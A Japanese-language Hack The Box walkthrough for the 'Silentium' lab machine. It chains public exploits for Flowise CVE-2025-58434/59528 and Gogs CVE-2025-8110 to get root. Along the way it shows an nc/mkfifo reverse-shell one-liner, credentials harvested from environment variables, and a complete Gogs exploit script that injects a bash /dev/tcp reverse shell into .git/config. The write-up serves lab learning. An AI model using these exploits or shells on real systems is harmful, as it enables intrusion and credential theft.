# Machine - silentium
　　
## port scan

```text
#script無し、全探索
┌──(kali㉿kali)-[~/htb/silentium]
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt silentium.htb  
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-19 03:30 -0400
Nmap scan report for silentium.htb (10.129.35.78)
Host is up (0.25s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

# その後、ポート指定して、スクリプト検索
┌──(kali㉿kali)-[~/htb/silentium]
└─$ nmap -sV -sC -Pn 80 --min-rate 500 -oN nmapSelected.txt staging.silentium.htb 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-19 04:05 -0400
Nmap scan report for 80 (0.0.0.80)
Host is up.
All 1000 scanned ports on 80 (0.0.0.80) are in ignored states.
Not shown: 1000 filtered tcp ports (no-response)

Nmap scan report for staging.silentium.htb (10.129.35.78)
Host is up (0.24s latency).
rDNS record for 10.129.35.78: silentium.htb
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Flowise - Build AI Agents, Visually
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 2 IP addresses (2 hosts up) scanned in 29.56 seconds

```

## Enumulation

### サブドメイン探索

サブドメインが無いか探索すると、stagingというサブドメインを見つけた。
`/etc/hosts` に下記を追加した。
> 10.129.35.78 silentium.htb staging.silentium.htb


サブドメインの辞書は[SecList]([https://github.com/danielmiessler/SecLists/blob/master/Discovery/DNS/subdomains-top1million-5000.txt](https://github.com/danielmiessler/SecLists/blob/master/Discovery/DNS/subdomains-top1million-5000.txt))  を使った。
( #SecList  は辞書がたくさん入っているgithubリポジトリで便利)
 
```
┌──(kali㉿kali)-[~/htb/silentium]
└─$ sudo wfuzz -w /home/kali/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -c -f wfuzz-output.txt -u "silentium.htb" -H "HOST:FUZZ.silentium.htb" --hc 301 --hh 6767  
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://silentium.htb/
Total requests: 110000

=====================================================================
ID           Response   Lines    Word       Chars       Payload                                                                                    
=====================================================================

000000060:   200        69 L     239 W      3142 Ch     "staging - staging"   
```

## Access

### HTTPに繋いでみる。

`http://silentium.htb/` にアクセスしてみるも、特に入力フォーム等もなく攻撃できなさそう。チームメンバの名前があったところがヒントか？

`http://staging.silentium.htb/signin` にアクセスしてみると、ログインフォームが表示された。

Flowiseというサービスが稼働しているらしい。
![alt text](assets/image20260419-1.png)

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

Flowiseについて調べてみると、オープンソースAI開発プラットフォームで、
コード・インジェクション脆弱性(RCE) CVE-2025-59528があるようだ。

https://iototsecnews.jp/2026/04/07/attackers-exploit-flowise-injection-vulnerability-as-15000-instances-remain-exposed/

さらに調べると、CVE-2025-58434 — Unauthenticated Account Takeoverで認証無しでパスワードリセットができるようだ。

https://github.com/AzureADTrent/CVE-2025-58434-59528

## Foothold

### Reverse shellを試してみる。

https://github.com/AzureADTrent/CVE-2025-58434-59528

`ben@silentium.htb`というメールアドレスを指定することで、RCEが成功し、リバースシェルが取得できた。


```bash
┌──(kali㉿kali)-[~/htb/silentium/CVE-2025-58434-59528]
└─$ python3 flowise_chain.py -t http://staging.silentium.htb -e ben@silentium.htb
                                                                              
 ┌──────────────────────────────────────────────────────────────┐
 │  Flowise CVE-2025-58434 + CVE-2025-59528                     │                                                                                           
 │  Unauthenticated ATO -> CustomMCP RCE                        │
 │  Affected: Flowise <= 3.0.5                                  │
 └──────────────────────────────────────────────────────────────┘
                                       
[*] Mode:        Command execution
[*] Command:     id              
[*] Target:      http://staging.silentium.htb

[*] Checking Flowise version...     
[*] Version:     3.0.5                                                        
[+] Version 3.0.5 is vulnerable.                                              

[*] Email:       ben@silentium.htb
[*] Step 1: CVE-2025-58434 — Requesting password reset token...
[+] Got tempToken for user 'admin'                                            
[*] Step 2: Resetting password to 'Pwn3d!2026'...
[+] Password reset successful.

```

シェルは取れたが、user.txt, root.txtがなく、flowiseしか動いてない。コンテナか？

環境変数にbenのパスワードパスワードらしき文字列を発見。

> SENDER_EMAIL=ben@silentium.htb
> SMTP_PASSWORD=r04D!!_R4ge


```
┌──(kali㉿kali)-[~/htb/silentium/CVE-2025-58434-59528]
└─$ nc -lvnp 8000
listening on [any] 8000 ...
connect to [10.10.14.241] from (UNKNOWN) [10.129.35.78] 36937
/bin/sh: can't access tty; job control turned off
/ # ls
bin
dev
etc
home
lib
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
/ # id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
/ # ps aux
PID   USER     TIME  COMMAND
    1 root      0:22 node /usr/local/bin/flowise start
 1879 root      0:00 /bin/sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.241 8000 >/tmp/f
 1882 root      0:00 cat /tmp/f
 1883 root      0:00 /bin/sh -i
 1884 root      0:00 nc 10.10.14.241 8000
 1899 root      0:00 ps aux

 ~ # env
FLOWISE_PASSWORD=F1l3_d0ck3r
ALLOW_UNAUTHORIZED_CERTS=true
NODE_VERSION=20.19.4
HOSTNAME=c78c3cceb7ba
YARN_VERSION=1.22.22
SMTP_PORT=1025
SHLVL=3
PORT=3000
HOME=/root
OLDPWD=/
SENDER_EMAIL=ben@silentium.htb
PUPPETEER_EXECUTABLE_PATH=/usr/bin/chromium-browser
JWT_ISSUER=ISSUER
JWT_AUTH_TOKEN_SECRET=AABBCCDDAABBCCDDAABBCCDDAABBCCDDAABBCCDD
LLM_PROVIDER=nvidia-nim
SMTP_USERNAME=test
SMTP_SECURE=false
JWT_REFRESH_TOKEN_EXPIRY_IN_MINUTES=43200
FLOWISE_USERNAME=ben
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
DATABASE_PATH=/root/.flowise
JWT_TOKEN_EXPIRY_IN_MINUTES=360
JWT_AUDIENCE=AUDIENCE
SECRETKEY_PATH=/root/.flowise
PWD=/root
SMTP_PASSWORD=r04D!!_R4ge
NVIDIA_NIM_LLM_MODE=managed
SMTP_HOST=mailhog
JWT_REFRESH_TOKEN_SECRET=AABBCCDDAABBCCDDAABBCCDDAABBCCDDAABBCCDD
SMTP_USER=test
```

### SSHでアクセス

`ben@silentium.htb`にSSHして、`r04D!!_R4ge`でログインできた。
user.txtゲット。



```
┌──(kali㉿kali)-[~/htb/silentium/CVE-2025-58434-59528]
└─$ ssh ben@silentium.htb   

ben@silentium:~$ ls
user.txt
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する 

```bash
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh
kali $ python3 -m http.server 8000

ben@silentium:~$ wget http://10.10.14.3:8000/linpeas.sh
ben@silentium:~$ chmod +x linpeas.sh
ben@silentium:~$ ./linpeas.sh -a > linpeas.txt

```

127.0.0.1で複数のサービスが動いてる。


```bash
╔══════════╣ Active Ports
╚ https://book.hacktricks.xyz/linux-unix/privilege-escalation#open-ports
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8025          0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:1025          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3000          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3001          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:37507         0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.54:53           0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
tcp6       0      0 :::80                   :::*                    LISTEN      -   
```

SSHローカルポートフォワーディングで127.0.0.1:8025にトンネルを掘る。

```bash
ssh -L 8025:127.0.0.1:8025 ben@silentium.htb 
```

ブラウザで```http://127.0.0.1:8025/```へアクセスする。。

gogsにアクセス
ssh -L 3001:127.0.0.1:3001 ben@silentium.htb

ブラウザでbenでログインできず。

/opt/gogs/gogs/custom/conf/app.ini
をみると、http://staging-v2-code.dev.silentium.htbというドメインがあった。
vmwareのhostsに追加する. localhostでアクセスするので127.0.0.1として追加する。

gogsに下記URLでアクセスする。
http://staging-v2-code.dev.silentium.htb:3001

```bash
RAND_NAME = Gogs
RUN_USER   = root
RUN_MODE   = prod

[server]
HTTP_ADDR        = 127.0.0.1
HTTP_PORT        = 3001
DOMAIN           = staging-v2-code.dev.silentium.htb
ROOT_URL         = http://staging-v2-code.dev.silentium.htb/
OFFLINE_MODE     = false
EXTERNAL_URL     = http://staging-v2-code.dev.silentium.htb:3001/
DISABLE_SSH      = false
SSH_PORT         = 22
START_SSH_SERVER = false

[database]
TYPE     = sqlite3
PATH     = /opt/gogs/data/gogs.db
HOST     = 127.0.0.1:5432
NAME     = gogs
SCHEMA   = public
USER     = gogs
PASSWORD = 
SSL_MODE = disable

[repository]
ROOT_PATH      = /root/gogs-repositories
DEFAULT_BRANCH = master
ROOT           = /root/gogs-repositories

[session]
PROVIDER = file

[log]
MODE      = file
LEVEL     = Info
ROOT_PATH = /opt/gogs/log

[security]
INSTALL_LOCK = true
SECRET_KEY   = sdsrcxSm0iC7wDO

[email]
ENABLED = false

[auth]
REQUIRE_EMAIL_CONFIRMATION  = false
DISABLE_REGISTRATION        = false
ENABLE_REGISTRATION_CAPTCHA = true
REQUIRE_SIGNIN_VIEW         = false

[user]
ENABLE_EMAIL_NOTIFICATION = false

[picture]
DISABLE_GRAVATAR        = false
ENABLE_FEDERATED_AVATAR = false

```


gogs には[CVE-2025-8110](https://github.com/zAbuQasem/gogs-CVE-2025-8110) というRCEがあった。

適当にアカウントを作成して、設設からAPIトークンを生成する

> 3137cdb1c99d8ab00a6f9ae1d822b6ff59e4af8c


> python3 CVE-2025-8110.py -u http://staging-v2-code.dev.silentium.htb:3001 -lh 10.10.14.241 -lp 8000 --username meruneru --password meruneru --token 3137cdb1c99d8ab00a6f9ae1d822b6ff59e4af8c

~~~python
#!/usr/bin/env python3
"""CVE-2025-8110 - Gogs Symlink Git Config Injection RCE"""

import requests
import subprocess
import tempfile
import os
import sys
import base64
import argparse

def main():
    parser = argparse.ArgumentParser(description='CVE-2025-8110 Gogs RCE')
    parser.add_argument('-u', '--url', required=True, help='Gogs URL')
    parser.add_argument('-lh', '--lhost', required=True, help='Listener host')
    parser.add_argument('-lp', '--lport', required=True, help='Listener port')
    parser.add_argument('--username', default='hacker')
    parser.add_argument('--password', default='Hacker123!')
    parser.add_argument('--token', default=None, help='Gogs API token')
    args = parser.parse_args()

    GOGS_URL = args.url.rstrip('/')
    HOST = "staging-v2-code.dev.silentium.htb"
    REPO = "pwn-repo"

    s = requests.Session()
    s.headers.update({"Host": HOST})

    # Authenticate
    if not args.token:
        r = s.post(f"{GOGS_URL}/api/v1/users/{args.username}/tokens",
                    auth=(args.username, args.password),
                    json={"name": "pwn-token"})
        token = r.json()["sha1"]
    else:
        token = args.token

    print(f"[+] Authenticated successfully")
    print(f"[+] Application token: {token}")
    s.headers.update({"Authorization": f"token {token}"})

    # Create repo
    r = s.post(f"{GOGS_URL}/api/v1/user/repos",
               json={"name": REPO, "private": False, "auto_init": False})
    print(f"    Repo creation status: {r.status_code}")

    # Build local repo with symlink
    work = tempfile.mkdtemp()
    os.chdir(work)
    subprocess.run(["git", "init"], capture_output=True)
    subprocess.run(["git", "config", "user.email", "h@h.com"], capture_output=True)
    subprocess.run(["git", "config", "user.name", "h"], capture_output=True)

    os.symlink(".git/config", os.path.join(work, "symlink"))
    open(os.path.join(work, "README.md"), "w").write("x\n")
    subprocess.run(["git", "add", "-A"], capture_output=True)
    subprocess.run(["git", "commit", "-m", "init"], capture_output=True)

    push_url = f"http://{args.username}:{args.password}@127.0.0.1:3001/{args.username}/{REPO}.git"
    subprocess.run(["git", "push", push_url, "master", "--force"],
                   capture_output=True, env={**os.environ, "GIT_TERMINAL_PROMPT": "0"})
    print("[+] Symlink pushed")

    # Get file SHA
    r = s.get(f"{GOGS_URL}/api/v1/repos/{args.username}/{REPO}/contents/symlink")
    sha = r.json()["sha"]

    # Malicious .git/config with reverse shell sshCommand
    config = f"""[core]
\trepositoryformatversion = 0
\tfilemode = true
\tbare = false
\tsshCommand = bash -c 'bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1'
[remote "origin"]
\turl = ssh://localhost/x
\tfetch = +refs/heads/*:refs/remotes/origin/*
[branch "master"]
\tremote = origin
\tmerge = refs/heads/master
"""

    # Overwrite .git/config via symlink
    r = s.put(f"{GOGS_URL}/api/v1/repos/{args.username}/{REPO}/contents/symlink",
              json={"content": base64.b64encode(config.encode()).decode(),
                    "message": "update", "sha": sha})
    print(f"[+] Exploit sent, check your listener!")

if __name__ == "__main__":
    main()
~~~

~~~bash
┌──(kali㉿kali)-[~/htb/silentium]
└─$ nc -lnvp 8000                                                           
listening on [any] 8000 ...
connect to [10.10.14.241] from (UNKNOWN) [10.129.37.221] 54698
bash: cannot set terminal process group (1522): Inappropriate ioctl for device
bash: no job control in this shell
root@silentium:/opt/gogs/gogs/data/tmp/local-repo/1# ls
ls
README.md
symlink
root@silentium:/opt/gogs/gogs/data/tmp/local-repo/1# cd
cdls
root@silentium:~# 
ls
gogs-repositories
root.txt
root@silentium:~# cat r 
cat root.txt 
~~~